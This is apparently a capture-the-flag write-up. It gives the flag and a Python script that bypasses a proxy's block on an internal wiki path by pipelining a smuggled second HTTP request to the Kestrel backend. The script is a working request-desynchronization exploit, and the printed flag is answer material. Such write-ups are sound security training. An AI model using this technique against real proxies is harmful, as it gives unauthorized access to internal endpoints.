Solved via HTTP pipelining/request desynchronization.

Flag:

```text
brunner{00ps_th4t_p4g3_w4s_1nt3rn4l}
```

The proxy blocks a direct request to `/wiki/internal/flag`, but allows a benign first request and forwards a second pipelined request to Kestrel:

```python
import socket, ssl

host = "welcome-aboard-3fddd24931caabcd-global.challs.brunnerne.xyz"

req = (
    f"POST /search HTTP/1.1\r\n"
    f"Host: {host}:1337\r\n"
    "Content-Length: 0\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
    f"GET /wiki/internal/flag HTTP/1.1\r\n"
    f"Host: {host}:1337\r\n"
    "Connection: close\r\n"
    "\r\n"
).encode()

ctx = ssl.create_default_context()
s = ctx.wrap_socket(socket.create_connection((host, 1337)),
                    server_hostname=host)
s.sendall(req)
s.settimeout(5)

data = b""
while True:
    try:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
    except socket.timeout:
        break

text = data.decode(errors="replace")
print(text)

import re
m = re.search(r"brunner\{[^}]+\}", text)
if m:
    print("FLAG:", m.group())
```

The first response is a `500`, followed by the internal wiki page containing the flag.